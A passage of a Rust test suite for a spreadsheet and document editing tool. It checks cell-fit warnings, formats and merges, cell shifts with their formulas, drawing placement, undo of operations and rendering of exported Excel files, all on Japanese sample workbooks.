        padded[0].contains("item 2 (style row 6)")
            && padded[0].contains("1 record(s) of 1 row(s)")
            && padded[0].contains("give --style-from 2"),
        "{padded:?}"
    );
    // A version of two changes writes both rows and takes no warning.
    let two = warnings("- {A: \"1.3\", C: 2026/12/12, E: 単価を追加}\n- {E: 税率を変更}\n");
    assert!(two.is_empty(), "{two:?}");
}

#[test]
fn values_warn_of_text_that_does_not_show_in_its_cell() {
    let (_temp, store) = project_bytes("layout.xlsx", &layout_book(), true);
    let long = "受注登録画面の初期表示で、ログインユーザの氏名と所属部署名を表示する。";
    let edited = values(
        &store,
        "layout.xlsx",
        false,
        json!([
            {"sheet":"概要","cell":"A1","before":"概要","after":long},
            {"sheet":"概要","cell":"A2","before":"概要","after":long},
            {"sheet":"概要","cell":"A3","before":"名称","after":"受注登録画面の画面名称と略称"},
            {"sheet":"概要","cell":"A4","before":"名称","after":"受注\n登録"},
            {"sheet":"概要","cell":"A5","before":"概要","after":long},
        ]),
        true,
    );
    let warnings: Vec<_> = edited["layout_warnings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|w| {
            (
                w["edit"].as_u64().unwrap(),
                w["cell"].as_str().unwrap(),
                w["issue"].as_str().unwrap(),
            )
        })
        .collect();
    assert_eq!(
        warnings,
        [
            (0, "A1", "row_grows"),
            (1, "A2", "clipped"),
            (2, "A3", "clipped"),
            (3, "A4", "line_breaks_hidden"),
            (4, "A5", "clipped"),
        ],
        "{edited}"
    );
    let merged = &edited["layout_warnings"][4];
    assert_eq!(merged["merged"], "A5:B5", "{merged}");
    assert_eq!(merged["estimate"]["available_lines"], 1, "{merged}");
    // A short text, and one running on over the empty B3, take none.
    let fitting = values(
        &store,
        "layout.xlsx",
        false,
        json!([
            {"sheet":"概要","cell":"A1","before":long,"after":"概要の説明"},
            {"sheet":"概要","cell":"A3","before":"受注登録画面の画面名称と略称","after":"受注登録の画面名称"},
        ]),
        true,
    );
    assert!(fitting.get("layout_warnings").is_none(), "{fitting}");
}

/// `documents format` changes formats, row heights, column widths and merges
/// in the cells as the operations before it leave them, and a row inserted
/// after it moves what it formats; values stay, and a merge hiding a value
/// is refused.
#[test]
fn formats_change_cells_and_move_with_later_operations() {
    let (_temp, store) = project_bytes("layout.xlsx", &layout_book(), true);
    let format = |args: &[&str], expected: bool| {
        let mut all = vec![
            "format",
            "layout.xlsx",
            "--sheet",
            "概要",
            "--reason",
            "体裁",
        ];
        all.extend(args);
        cli(&store, &all, expected)
    };
    let copied = format(&["--range", "A1:C1", "--from", "A2", "--id", "copy"], true);
    assert_eq!(copied["operation"]["from"], "A2", "{copied}");
    format(&["--range", "A3", "--wrap", "true"], true);
    format(&["--range", "A2", "--row-height", "30"], true);
    format(&["--range", "B1", "--column-width", "20"], true);
    format(&["--range", "A5:B5", "--unmerge"], true);
    format(&["--range", "A4:B4", "--merge"], true);
    let refused = format(&["--range", "A3:C3", "--merge"], false);
    assert_eq!(refused["error"]["code"], "writeback_refused", "{refused}");
    assert!(
        refused["error"]["message"].as_str().unwrap().contains("C3"),
        "{refused}"
    );
    cli(
        &store,
        &[
            "rows",
            "insert",
            "layout.xlsx",
            "--sheet",
            "概要",
            "--after",
            "1",
            "--count",
            "1",
            "--reason",
            "行を追加",
        ],
        true,
    );
    // An earlier operation cannot go while a format depends on its cells.
    let listed = cli(&store, &["operations", "list", "layout.xlsx"], true);
    assert_eq!(listed["page"]["total"], 7, "{listed}");
    let candidate = export(&store, "layout.xlsx", "layout.xlsx");
    let package = fs::read(&candidate).unwrap();
    let sheet = {
        use std::io::Read;
        let mut archive = zip::ZipArchive::new(std::io::Cursor::new(&package)).unwrap();
        let mut text = String::new();
        archive
            .by_name("xl/worksheets/sheet1.xml")
            .unwrap()
            .read_to_string(&mut text)
            .unwrap();
        text
    };
    for expected in [
        r#"<cols><col min="1" max="1" width="10" customWidth="1"/><col min="2" max="2" width="20" customWidth="1"/><col min="3" max="3" width="10" customWidth="1"/></cols>"#,
        r#"<c r="A1" s="1" t="inlineStr">"#,
        r#"<c r="B1" s="1"/><c r="C1" s="1"/>"#,
        r#"<row r="3" ht="30" customHeight="1">"#,
        r#"<mergeCell ref="A5:B5"/>"#,
    ] {
        assert!(sheet.contains(expected), "{expected}\n{sheet}");
    }
    assert!(!sheet.contains(r#"<mergeCell ref="A6:B6"/>"#), "{sheet}");
    let book = Workbook::from_bytes(package.clone()).unwrap();
    let wrapped = book.cells[0]
        .iter()
        .find(|cell| &*cell.address == "A4")
        .unwrap()
        .format;
    // A3, now A4, wraps: the format it takes is the wrapping one the
    // workbook holds, not a copy of it.
    assert_eq!(wrapped, 1);
    assert_eq!(cells(package, "概要")["A4"], json!("名称"));
}

/// A price list: items A2:A4 with quantities (B), prices (C) and their
/// products (D, formulas), and a note in row 6.
fn price_book() -> Vec<u8> {
    use std::io::Write;
    const MAIN: &str = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
    const REL: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
    let text = |cell: &str, text: &str| {
        format!(r#"<c r="{cell}" t="inlineStr"><is><t>{text}</t></is></c>"#)
    };
    let number = |cell: &str, value: u32| format!(r#"<c r="{cell}"><v>{value}</v></c>"#);
    let product =
        |row: u32, value: u32| format!(r#"<c r="D{row}"><f>B{row}*C{row}</f><v>{value}</v></c>"#);
    let mut rows = format!(
        r#"<row r="1">{}{}{}{}</row>"#,
        text("A1", "品目"),
        text("B1", "数量"),
        text("C1", "単価"),
        text("D1", "金額")
    );
    for (row, (item, quantity, price)) in
        (2..).zip([("りんご", 2, 100), ("みかん", 3, 50), ("ぶどう", 1, 300)])
    {
        rows.push_str(&format!(
            r#"<row r="{row}">{}{}{}{}</row>"#,
            text(&format!("A{row}"), item),
            number(&format!("B{row}"), quantity),
            number(&format!("C{row}"), price),
            product(row, quantity * price)
        ));
    }
    rows.push_str(&format!(
        r#"<row r="6">{}{}{}</row>"#,
        text("A6", "備考"),
        text("B6", "税込"),
        text("C6", "送料別")
    ));
    let sheet = format!(r#"<worksheet xmlns="{MAIN}"><sheetData>{rows}</sheetData></worksheet>"#);
    let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (name, content) in [
        (
            "[Content_Types].xml",
            r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/><Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/></Types>"#.to_owned(),
        ),
        (
            "_rels/.rels",
            format!(r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}/officeDocument" Target="xl/workbook.xml"/></Relationships>"#),
        ),
        (
            "xl/workbook.xml",
            format!(r#"<workbook xmlns="{MAIN}" xmlns:r="{REL}"><sheets><sheet name="価格" sheetId="1" r:id="rId1"/></sheets></workbook>"#),
        ),
        (
            "xl/_rels/workbook.xml.rels",
            format!(r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}/worksheet" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="{REL}/styles" Target="styles.xml"/></Relationships>"#),
        ),
        (
            "xl/styles.xml",
            format!(r#"<styleSheet xmlns="{MAIN}"><fonts count="1"><font><sz val="11"/><name val="Calibri"/></font></fonts><fills count="2"><fill><patternFill patternType="none"/></fill><fill><patternFill patternType="gray125"/></fill></fills><borders count="1"><border/></borders><cellStyleXfs count="1"><xf/></cellStyleXfs><cellXfs count="1"><xf/></cellXfs></styleSheet>"#),
        ),
        ("xl/worksheets/sheet1.xml", sheet),
    ] {
        zip.start_file(name, zip::write::SimpleFileOptions::default())
            .unwrap();
        zip.write_all(content.as_bytes()).unwrap();
    }
    zip.finish().unwrap().into_inner()
}

/// `documents cells` inserts and deletes cells, shifting those beside them
/// within the range's columns or rows: the content shows each value where
/// its cell ends at once, an inserted cell takes a value, a deleted one's
/// value goes with it, and formulas follow the cells they read.
#[test]
fn cells_shift_with_their_values_within_their_band() {
    let (_temp, store) = project_bytes("price.xlsx", &price_book(), true);
    let imported = files(&store, "price.xlsx")["content/価格.yml"].clone();
    let shift = |args: &[&str], expected: bool| {
        let mut all = vec!["cells"];
        all.extend(args);
        all.extend(["price.xlsx", "--sheet", "価格", "--reason", "表の修正"]);
        cli(&store, &all, expected)
    };
    let inserted = shift(
        &[
            "insert", "--range", "B3:C3", "--shift", "down", "--id", "gap",
        ],
        true,
    );
    assert_eq!(inserted["state"], "written", "{inserted}");
    assert_eq!(inserted["moved_values"], 6, "{inserted}");
    assert_eq!(inserted["check"]["state"], "needs_review", "{inserted}");
    let page = String::from_utf8(files(&store, "price.xlsx")["content/価格.yml"].clone()).unwrap();
    // The inserted cells fill the gap; the cells below show one row lower.
    let written = values(
        &store,
        "price.xlsx",
        false,
        json!([{"sheet":"価格","element":"cell_r3_B","before":null,"after":5}]),
        true,
    );
    assert_eq!(written["state"], "written", "{written}\n{page}");
    // B6 shows at B7 below the inserted cells, edited there.
    values(
        &store,
        "price.xlsx",
        false,
        json!([{"sheet":"価格","element":"cell_r7_B","before":"税込","after":"税抜"}]),
        true,
    );
    let deleted = shift(
        &["delete", "--range", "B7", "--shift", "left", "--id", "tidy"],
        true,
    );
    assert_eq!(
        deleted["deleted"],
        json!([{"block":"table-1","row":"r7","column":"B","value":"税抜"}]),
        "{deleted}"
    );
    let refused = shift(&["insert", "--range", "B2", "--shift", "up"], false);
    assert_eq!(refused["error"]["code"], "invalid_arguments", "{refused}");
    let candidate = export(&store, "price.xlsx", "price.xlsx");
    let package = fs::read(&candidate).unwrap();
    let written = cells(package.clone(), "価格");
    for (cell, value) in [
        ("A3", json!("みかん")),
        ("B3", json!(5)),
        ("B4", json!(3)),
        ("C4", json!(50)),
        ("A4", json!("ぶどう")),
        ("B5", json!(1)),
        ("C5", json!(300)),
        ("A6", json!("備考")),
        ("B7", json!("送料別")),
    ] {
        assert_eq!(written[cell], value, "{cell}: {written:?}");
    }
    assert!(
        !written.contains_key("C3") || written["C3"].is_null(),
        "{written:?}"
    );
    assert!(
        !written.contains_key("C7") || written["C7"].is_null(),
        "{written:?}"
    );
    let book = Workbook::from_bytes(package).unwrap();
    let formula = |address: &str| {
        book.cells[0]
            .iter()
            .find(|cell| &*cell.address == address)
            .and_then(|cell| cell.formula.clone())
    };
    // D3 reads the cells it read, now one row lower; D2 reads cells that stay.
    assert_eq!(formula("D3").as_deref(), Some("B4*C4"));
    assert_eq!(formula("D2").as_deref(), Some("B2*C2"));
    // Taken back, the last first, the cells are where they were: the
    // deleted one comes back, and the value of an inserted one goes.
    let refused = cli(
        &store,
        &["operations", "remove", "price.xlsx", "--id", "gap"],
        false,
    );
    assert_eq!(refused["error"]["dependents"], json!(["tidy"]), "{refused}");
    let restored = cli(
        &store,
        &["operations", "remove", "price.xlsx", "--id", "tidy"],
        true,
    );
    assert_eq!(restored["restored_values"], 1, "{restored}");
    assert_eq!(restored["reapplied_edits"], 1, "{restored}");
    let page = String::from_utf8(files(&store, "price.xlsx")["content/価格.yml"].clone()).unwrap();
    assert!(page.contains("税抜") && !page.contains("税込"), "{page}");
    let removed = cli(
        &store,
        &["operations", "remove", "price.xlsx", "--id", "gap"],
        true,
    );
    assert_eq!(removed["removed_values"], 1, "{removed}");
    assert_eq!(
        String::from_utf8(files(&store, "price.xlsx")["content/価格.yml"].clone()).unwrap(),
        String::from_utf8(imported).unwrap().replace("税込", "税抜")
    );
    // A shift reaching part of a merge is refused before anything is written.
    cli(
        &store,
        &[
            "format",
            "price.xlsx",
            "--sheet",
            "価格",
            "--range",
            "E1:F1",
            "--merge",
            "--reason",
            "見出し",
        ],
        true,
    );
    let before = files(&store, "price.xlsx");
    let refused = shift(&["insert", "--range", "E1", "--shift", "down"], false);
    assert_eq!(refused["error"]["code"], "writeback_refused", "{refused}");
    assert_eq!(files(&store, "price.xlsx"), before);
}

/// Formulas shifted with their cells keep their text and cached results at
/// the place they end, reading the cells they read.
#[test]
fn shifted_formulas_keep_their_results() {
    let (_temp, store) = project_bytes("price.xlsx", &price_book(), true);
    let shifted = cli(
        &store,
        &[
            "cells",
            "insert",
            "price.xlsx",
            "--sheet",
            "価格",
            "--range",
            "D3",
            "--shift",
            "down",
            "--reason",
            "金額をずらす",
        ],
        true,
    );
    assert_eq!(shifted["moved_values"], 2, "{shifted}");
    let page = String::from_utf8(files(&store, "price.xlsx")["content/価格.yml"].clone()).unwrap();
    // みかん's row has no amount; ぶどう's row shows the amount of みかん.
    assert!(
        page.contains("単価: 50\n    - 品目: ぶどう")
            && page.contains("単価: 300\n      金額: =B3*C3"),
        "{page}"
    );
    let candidate = export(&store, "price.xlsx", "price.xlsx");
    let book = Workbook::from_bytes(fs::read(&candidate).unwrap()).unwrap();
    let formula = |address: &str| {
        book.cells[0]
            .iter()
            .find(|cell| &*cell.address == address)
            .and_then(|cell| cell.formula.clone())
    };
    assert_eq!(formula("D3"), None);
    assert_eq!(formula("D4").as_deref(), Some("B3*C3"));
    assert_eq!(formula("D5").as_deref(), Some("B4*C4"));
    // Taken back, the formulas are where they were; deleted and taken back,
    // the formula deleted comes back.
    let imported = files(&store, "price.xlsx")["content/価格.yml"].clone();
    let list = cli(&store, &["operations", "list", "price.xlsx"], true);
    let id = list["items"][0]["id"].as_str().unwrap().to_owned();
    cli(
        &store,
        &["operations", "remove", "price.xlsx", "--id", &id],
        true,
    );
    let restored = files(&store, "price.xlsx")["content/価格.yml"].clone();
    assert_ne!(restored, imported);
    // みかん's =B3*C3 is back between =B2*C2 and =B4*C4, filled down.
    assert!(
        String::from_utf8(restored.clone())
            .unwrap()
            .contains("金額: =B2*C2\n      fill_down:\n        金額: 3\n    - 品目: みかん"),
        "{}",
        String::from_utf8(restored).unwrap()
    );
    let deleted = cli(
        &store,
        &[
            "cells",
            "delete",
            "price.xlsx",
            "--sheet",
            "価格",
            "--range",
            "D3",
            "--shift",
            "up",
            "--reason",
            "金額を消す",
            "--id",
            "drop",
        ],
        true,
    );
    assert_eq!(
        deleted["deleted"],
        json!([{"block":"formulas","row":"c-1-D3","column":"formula","value":"=B3*C3"}]),
        "{deleted}"
    );
    cli(
        &store,
        &["operations", "remove", "price.xlsx", "--id", "drop"],
        true,
    );
    assert_eq!(files(&store, "price.xlsx")["content/価格.yml"], restored);
}

/// Applied, a cell shift leaves the original with the cells where the
/// content showed them, and the document reads it back as it showed them.
#[test]
fn applied_cell_shifts_read_back_as_shown() {
    let (_temp, store) = project_bytes("price.xlsx", &price_book(), true);
    cli(
        &store,
        &[
            "cells",
            "insert",
            "price.xlsx",
            "--sheet",
            "価格",
            "--range",
            "B3:C3",
            "--shift",
            "down",
            "--reason",
            "品目の間を空ける",
        ],
        true,
    );
    values(
        &store,
        "price.xlsx",
        false,
        json!([{"sheet":"価格","element":"cell_r3_B","before":null,"after":5}]),
        true,
    );
    let shown = files(&store, "price.xlsx")["content/価格.yml"].clone();
    export(&store, "price.xlsx", "price.xlsx");
    let applied = cli(
        &store,
        &[
            "apply",
            "price.xlsx",
            "--reviewer",
            "fixture",
            "--reason",
            "fixture",
            "--layout-reviewed",
        ],
        true,
    );
    assert_eq!(applied["state"], "adopted", "{applied}");
    let checked = cli(&store, &["check", "price.xlsx"], true);
    assert_eq!(
        checked["items"][0]["pending_operations"]
            .as_u64()
            .unwrap_or(0),
        0,
        "{checked}"
    );
    let original = cells(
        fs::read(store.root.join("docs/price.xlsx")).unwrap(),
        "価格",
    );
    assert_eq!(original["B3"], json!(5));
    assert_eq!(original["B4"], json!(3));
    assert_eq!(original["C5"], json!(300));
    assert_eq!(original["B7"], json!("税込"));
    // Pending, a formula shows the text the original holds, =B2*C2 filled
    // down to =B4*C4; applied, the text Excel writes as its cells move, which
    // no longer fills down.
    let pending = "      金額: =B2*C2\n      fill_down:\n        金額: 3\n    - 品目: みかん\n      数量: 5\n    - 品目: ぶどう\n      数量: 3\n      単価: 50\n";
    let shown = String::from_utf8(shown).unwrap();
    assert!(shown.contains(pending), "{shown}");
    assert_eq!(
        String::from_utf8(files(&store, "price.xlsx")["content/価格.yml"].clone()).unwrap(),
        shown.replace(
            pending,
            "      金額: =B2*C2\n    - 品目: みかん\n      数量: 5\n      金額: =B4*C4\n    - 品目: ぶどう\n      数量: 3\n      単価: 50\n      金額: =B5*C5\n"
        )
    );
}

/// A sheet with a box (2), a box joined by a connector (6, connector 7) and
/// a group (8) holding a box (9).
fn drawing_sheet() -> Vec<u8> {
    use crate::support::hard_cases::{BODY, Sheet, anchor, shape, workbook};
    let mut sheet = Sheet::default();
    sheet.put("A1", "構成", BODY);
    sheet.put("A20", "注記", BODY);
    let connector = r#"<xdr:cxnSp macro=""><xdr:nvCxnSpPr><xdr:cNvPr id="7" name="Connector 7"/><xdr:cNvCxnSpPr><a:stCxn id="2" idx="3"/><a:endCxn id="6" idx="1"/></xdr:cNvCxnSpPr></xdr:nvCxnSpPr><xdr:spPr><a:prstGeom prst="straightConnector1"><a:avLst/></a:prstGeom></xdr:spPr></xdr:cxnSp>"#;
    let group = format!(
        r#"<xdr:grpSp><xdr:nvGrpSpPr><xdr:cNvPr id="8" name="Group 8"/><xdr:cNvGrpSpPr/></xdr:nvGrpSpPr><xdr:grpSpPr><a:xfrm><a:off x="0" y="0"/><a:ext cx="100" cy="100"/><a:chOff x="0" y="0"/><a:chExt cx="100" cy="100"/></a:xfrm></xdr:grpSpPr>{}</xdr:grpSp>"#,
        shape(9, "rect", "内側")
    );
    sheet.set_drawing(
        [
            anchor("B2:D5", &shape(2, "rect", "利用者")),
            anchor("F2:H5", &shape(6, "rect", "サーバ")),
            anchor("D3:F3", connector),
            anchor("J2:L5", &group),
        ]
        .concat(),
    );
    workbook(vec![("構成".into(), sheet)])
}

/// `documents drawings place` changes how later rows move an object
/// (placement), and moves and sizes one by the cells of its corners, which
/// later rows move as they move the cells; joined connectors are named, and
/// an object inside a group is placed with its group.
#[test]
fn drawings_are_placed_and_move_with_later_operations() {
    let (_temp, store) = project_bytes("drawing.xlsx", &drawing_sheet(), true);
    let place = |args: &[&str], expected: bool| {
        let mut all = vec![
            "drawings",
            "place",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--reason",
            "配置",
        ];
        all.extend(args);
        cli(&store, &all, expected)
    };
    place(
        &[
            "--drawing",
            "xl/drawings/drawing1.xml#2",
            "--placement",
            "oneCell",
        ],
        true,
    );
    let moved = place(
        &[
            "--drawing",
            "xl/drawings/drawing1.xml#6",
            "--from",
            "F8",
            "--to",
            "I12",
        ],
        true,
    );
    assert_eq!(
        moved["joined_connectors"],
        json!(["xl/drawings/drawing1.xml#7"]),
        "{moved}"
    );
    let grouped = place(
        &[
            "--drawing",
            "xl/drawings/drawing1.xml#9",
            "--placement",
            "absolute",
        ],
        false,
    );
    assert!(
        grouped["error"]["message"]
            .as_str()
            .unwrap()
            .contains("xl/drawings/drawing1.xml#8"),
        "{grouped}"
    );
    cli(
        &store,
        &[
            "rows",
            "insert",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--after",
            "3",
            "--count",
            "2",
            "--reason",
            "行を追加",
        ],
        true,
    );
    let candidate = export(&store, "drawing.xlsx", "drawing.xlsx");
    let drawing = {
        use std::io::Read;
        let mut archive =
            zip::ZipArchive::new(std::io::Cursor::new(fs::read(&candidate).unwrap())).unwrap();
        let mut text = String::new();
        archive
            .by_name("xl/drawings/drawing1.xml")
            .unwrap()
            .read_to_string(&mut text)
            .unwrap();
        text
    };
    let corners = |id: u32| -> (Option<String>, Vec<(u32, u32)>) {
        let doc = roxmltree::Document::parse(&drawing).unwrap();
        let anchor = doc
            .descendants()
            .find(|n| n.tag_name().name() == "cNvPr" && n.attribute("id") == Some(&id.to_string()))
            .unwrap()
            .ancestors()
            .find(|n| n.tag_name().name() == "twoCellAnchor")
            .unwrap();
        let marker = |name: &str| {
            let marker = anchor
                .children()
                .find(|n| n.tag_name().name() == name)
                .unwrap();
            let number = |field: &str| -> u32 {
                marker
                    .children()
                    .find(|n| n.tag_name().name() == field)
                    .unwrap()
                    .text()
                    .unwrap()
                    .parse()
                    .unwrap()
            };
            (number("col"), number("row"))
        };
        (
            anchor.attribute("editAs").map(str::to_owned),
            vec![marker("from"), marker("to")],
        )
    };
    // The box moving only keeps its size over the two rows inserted in it.
    assert_eq!(corners(2), (Some("oneCell".into()), vec![(1, 1), (4, 5)]));
    // F8:I12 is moved down two rows: 0-based columns 5..8, rows 9..13.
    assert_eq!(corners(6), (None, vec![(5, 9), (8, 13)]));
    // The others move and size as they did.
    assert_eq!(corners(8).1, vec![(9, 1), (12, 7)]);
}

/// `export --calculate` writes the results Excel calculates into the
/// candidate, including those of formulas on cells the edits change.
#[test]
#[ignore = "requires Windows with desktop Excel"]
fn native_export_writes_the_results_excel_calculates() {
    let (_temp, store) = project("order.xlsx", true);
    values(
        &store,
        "order.xlsx",
        false,
        json!([{"sheet":"受注","cell":"B2","before":2,"after":3}]),
        true,
    );
    cli(
        &store,
        &["review", "order.xlsx", "--reviewer", "fixture"],
        true,
    );
    let candidate = store.root.join(".arp/cache/export/order.xlsx");
    let exported = cli(
        &store,
        &[
            "export",
            "order.xlsx",
            "--out",
            candidate.to_str().unwrap(),
            "--calculate",
        ],
        true,
    );
    let calculation = &exported["calculation"];
    assert_eq!(calculation["state"], "calculated", "{exported}");
    assert_eq!(calculation["missing"], 0, "{exported}");
    assert_eq!(
        exported["requires_excel_recalculation"], false,
        "{exported}"
    );
    assert_eq!(
        cells(fs::read(&candidate).unwrap(), "受注")["E2"],
        json!(3601.5)
    );
    // The report's hash is the candidate's, results included.
    let report: Value =
        serde_json::from_slice(&fs::read(candidate.with_extension("xlsx.report.json")).unwrap())
            .unwrap();
    assert_eq!(
        report["output_sha256"],
        hash(&fs::read(&candidate).unwrap())
    );
}

#[test]
#[ignore = "requires Windows with desktop Excel, Word and PowerPoint"]
fn native_render_draws_exported_candidates() {
    for (name, place) in [
        ("order.xlsx", vec!["--sheet", "受注"]),
        ("order.docx", vec![]),
        ("order.pptx", vec!["--page", "2"]),
        ("order.pdf", vec!["--page", "2"]),
    ] {
        let (_temp, store) = project(name, true);
        if name == "order.xlsx" {
            values(
                &store,
                name,
                false,
                json!([{"sheet":"受注","cell":"B2","before":2,"after":3},
                    {"sheet":"受注","cell":"B60","before":null,"after":"離れた行"},
                    {"sheet":"保持","cell":"A1","before":"別シートは変更しない","after":"別シートも変更する"}]),
                true,
            );
        }
        if name == "order.pptx" {
            // A hidden slide is rendered too, in its place.
            cli(
                &store,
                &[
                    "slides", "hide", name, "--slide", "slide-2", "--reason", "Hide",
                ],
                true,
            );
        }
        let candidate = export(&store, name, name);
        let image = store.root.join(format!("{name}.png"));
        let mut args = vec![
            "render",
            name,
            "--candidate",
            candidate.to_str().unwrap(),
            "--out",
            image.to_str().unwrap(),
        ];
        args.extend(place);
        let rendered = cli(&store, &args, true);
        assert_eq!(rendered["state"], "rendered", "{rendered}");
        assert!(rendered["width"].as_u64().unwrap() > 1);
        let png = fs::read(&image).unwrap();
        assert!(png.starts_with(b"\x89PNG"));
        if name != "order.xlsx" {
            assert!(rendered["pages"].as_u64().unwrap() >= 1);
        }
        if name == "order.pptx" {
            assert_eq!(rendered["pages"], 2, "{rendered}");
        }
        // Export renders the places it changed beside the file it writes:
        // the sheet around the changed cell, the pages of other documents.
        let drawn = store
            .root
            .join(".arp/cache/export")
            .join(format!("drawn-{name}"));
        let exported = cli(
            &store,
            &["export", name, "--out", drawn.to_str().unwrap()],
            true,
        );
        let render = &exported["render"];
        assert_eq!(render["failures"], json!([]), "{exported}");
        let images = render["images"].as_array().unwrap();
        assert!(!images.is_empty(), "{exported}");
        for image in images {
            let png = fs::read(image["image"].as_str().unwrap()).unwrap();
            assert!(png.starts_with(b"\x89PNG"), "{image}");
        }
        if name == "order.xlsx" {
            // A place on each changed sheet, drawn in one Excel: around the
            // changed cell, or the changed rows far apart alone, below the
            // heading of their table.
            assert_eq!(images.len(), 2, "{exported}");
            assert_eq!(images[0]["sheet"], "保持", "{exported}");
            assert!(
                images[0]["range"].as_str().unwrap().starts_with("A1:"),
                "{exported}"
            );
            assert_eq!(images[1]["sheet"], "受注", "{exported}");
            assert_eq!(images[1]["rows"], "2, 60", "{exported}");
            assert_eq!(images[1]["heading_rows"], "1", "{exported}");
            assert!(
                images[1]["columns"].as_str().unwrap().starts_with("A:"),
                "{exported}"
            );
            assert_ne!(
                fs::read(images[0]["image"].as_str().unwrap()).unwrap(),
                fs::read(images[1]["image"].as_str().unwrap()).unwrap()
            );
            assert!(render.get("unrendered").is_none(), "{exported}");
            // documents render draws given rows alone too, no taller than
            // the three rows it shows.
            let rows = store.root.join("rows.png");
            let drawn_rows = cli(
                &store,
                &[
                    "render",
                    name,
                    "--candidate",
                    drawn.to_str().unwrap(),
                    "--sheet",
                    "受注",
                    "--rows",
                    "2,60",
                    "--out",
                    rows.to_str().unwrap(),
                ],
                true,
            );
            assert_eq!(
                (
                    drawn_rows["rows"].clone(),
                    drawn_rows["heading_rows"].clone()
                ),
                (json!("2, 60"), json!("1")),
                "{drawn_rows}"
            );
            assert!(drawn_rows["height"].as_u64().unwrap() < 150, "{drawn_rows}");
        } else {
            assert_eq!(
                images.len() as u64,
                render["pages"].as_u64().unwrap().min(10)
            );
        }
        // A file export did not write is not rendered.
        let stray = store.root.join(".arp/cache/export/stray.pdf");
        fs::write(&stray, b"%PDF-1.4").unwrap();
        cli(
            &store,
            &[
                "render",
                name,
                "--candidate",
                stray.to_str().unwrap(),
                "--out",
                store.root.join("stray.png").to_str().unwrap(),
            ],
            false,
        );
    }
}

/// Export draws what a change shows past the cells around it: text that
/// runs on into the empty cells on its right, the rest of a merge the
/// range would cut, and a shape over the changed cells.
#[test]
#[ignore = "requires Windows with desktop Excel, Word and PowerPoint"]
fn native_render_widens_to_what_a_change_shows() {
    use crate::support::hard_cases::{BODY, Sheet, anchor, shape, workbook};
    let long = "右の空いたセルへはみ出して表示される長い説明文です。".repeat(2);
    let mut text = Sheet::default();
    text.put("B2", "説明", BODY);
    let mut merged = Sheet::default();
    merged.merge("H20:Z20", "結合した欄", BODY);
    let mut drawn = Sheet::default();
    drawn.put("C31", "図の下", BODY);
    drawn.set_drawing(anchor("C30:L40", &shape(2, "rect", "処理")));
    let book = workbook(vec![
        ("文".into(), text),
        ("結合".into(), merged),
        ("図".into(), drawn),
    ]);
    let name = "wide.xlsx";
    let (_temp, store) = project_bytes(name, &book, true);
    values(
        &store,
        name,
        false,
        json!([{"sheet":"文","cell":"B2","before":"説明","after":long},
            {"sheet":"結合","cell":"H20","before":"結合した欄","after":"結合した欄を直す"},
            {"sheet":"図","cell":"C31","before":"図の下","after":"図の下を直す"}]),
        true,
    );
    export(&store, name, name);
    let out = store.root.join(".arp/cache/export/drawn-wide.xlsx");
    let exported = cli(
        &store,
        &["export", name, "--out", out.to_str().unwrap()],
        true,
    );
    let render = &exported["render"];
    assert_eq!(render["failures"], json!([]), "{exported}");
    // The last column and row of the range drawn on each sheet.
    let corner = |sheet: &str| -> (u32, u32) {
        let image = render["images"]
            .as_array()
            .unwrap()
            .iter()
            .find(|image| image["sheet"] == sheet)
            .unwrap_or_else(|| panic!("no image of {sheet}: {exported}"));
        let range = image["range"].as_str().unwrap();
        let end = range.rsplit(':').next().unwrap();
        crate::support::hard_cases::coordinate(end)
    };
    // Around B2 alone the range would end at D; the text runs on past H.
    assert!(corner("文").0 >= 8, "{exported}");
    // The merge ends at Z.
    assert!(corner("結合").0 >= 26, "{exported}");
    // The shape ends in L40.
    let (column, row) = corner("図");
    assert!(column >= 12 && row >= 40, "{exported}");
}

/// The text of the part `name` of the workbook at `path`.
fn part_text(path: &Path, name: &str) -> String {
    use std::io::Read;
    let mut archive = zip::ZipArchive::new(std::io::Cursor::new(fs::read(path).unwrap())).unwrap();
    let mut text = String::new();
    archive
        .by_name(name)
        .unwrap()
        .read_to_string(&mut text)
        .unwrap();
    text
}

/// The sides (`L`, `R`, `T`, `B`) the format of the cell `address` of the
/// first sheet of the workbook at `path` draws, and whether it is filled.
fn drawn(path: &Path, address: &str) -> (String, bool) {
    let sheet = part_text(path, "xl/worksheets/sheet1.xml");
    let styles = part_text(path, "xl/styles.xml");
    let sheet = roxmltree::Document::parse(&sheet).unwrap();
    let styles = roxmltree::Document::parse(&styles).unwrap();
    let style: usize = sheet
        .descendants()
        .find(|n| n.tag_name().name() == "c" && n.attribute("r") == Some(address))
        .and_then(|c| c.attribute("s"))
        .unwrap_or("0")
        .parse()
        .unwrap();
    let list = |name: &str| -> Vec<roxmltree::Node<'_, '_>> {
        styles
            .descendants()
            .find(|n| n.tag_name().name() == name)
            .unwrap()
            .children()
            .filter(roxmltree::Node::is_element)
            .collect()
    };
    let xf = list("cellXfs")[style];
    let index = |name: &str| -> usize { xf.attribute(name).unwrap_or("0").parse().unwrap() };
    let border = list("borders")[index("borderId")];
    let sides = ["left", "right", "top", "bottom"]
        .iter()
        .zip(["L", "R", "T", "B"])
        .filter(|(side, _)| {
            border
                .children()
                .any(|n| n.tag_name().name() == **side && n.attribute("style").is_some())
        })
        .map(|(_, letter)| letter)
        .collect();
    (sides, index("fillId") > 1)
}

/// A column inserted beside a bordered block or merge takes the format of
/// the cell to its left, keeping only the lines the cells on both sides of
/// it draw alike, as Excel does: inside a table its cells draw the table's
